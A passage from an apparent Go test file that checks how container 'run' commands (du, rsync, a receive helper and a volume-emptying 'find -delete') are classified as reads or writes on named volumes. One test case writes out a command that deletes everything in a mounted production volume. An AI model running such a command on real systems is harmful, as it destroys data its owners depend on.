		{[]string{"run", "-v", "/space/mnt/shop-prod:/m:ro", "-v", "shop-prod_db:/v/db:ro", "util:1", "du", "-sk", "/m/data", "/v/db"}, activity.DoorFormClass("du"), []string{"shop-prod", "shop-prod"}, false},
		{[]string{"run", "-v", "/space/mnt/shop-prod:/mnt", "util:1", "find", "/mnt", "-mindepth", "1", "-delete"}, activity.DoorFormClass("empty"), []string{"shop-prod"}, false},
		{[]string{"run", "-v", "/space/mnt/shop-prod:/src:ro", "-v", "/space/mnt/shop-dev:/dst", "util:1", "rsync", "-a", "/src/data/", "/dst/data/"}, activity.DoorFormClass("rsync"), []string{"shop-prod", "shop-dev"}, false},
		{[]string{"run", "-v", "/space/clones/shop/abc/mnt:/src:ro", "-v", "/space/mnt/shop-dev:/dst", "util:1", "rsync", "-a", "/src/data/", "/dst/data/"}, activity.DoorFormClass("rsync"), []string{"shop-dev"}, true},
		{receive("/space/mnt/shop-prod/data:/mnt/data", "devopsy::data/", "/mnt/data/"), activity.DoorFormClass("receive"), []string{"shop-prod"}, false},
	} {
		a, err := decide(t, c.argv...)
		if err != nil {
			t.Errorf("%q: %v", c.argv, err)
			continue
		}
		if a.Class != c.class || !slices.Equal(a.Names, c.names) || a.Unplaced != c.unplaced {
			t.Errorf("%q: class %q on %q (unplaced %v), want %q on %q (%v)", c.argv, a.Class, a.Names, a.Unplaced, c.class, c.names, c.unplaced)
		}
	}
	// Every form of the table has its class, and only the forms that read are classed so.
	for _, f := range forms(testKnown) {
		if reads := slices.Contains(activity.DoorReadForms, f.name); activity.DoorClassReads(activity.DoorFormClass(f.name)) != reads {
			t.Errorf("form %s: reads %v", f.name, reads)
		}
	}
	// An Action no branch classed is written all the same.
	if activity.DoorClassReads((&Action{}).Class) {
		t.Error("a request with no class is taken for a read")
	}
}
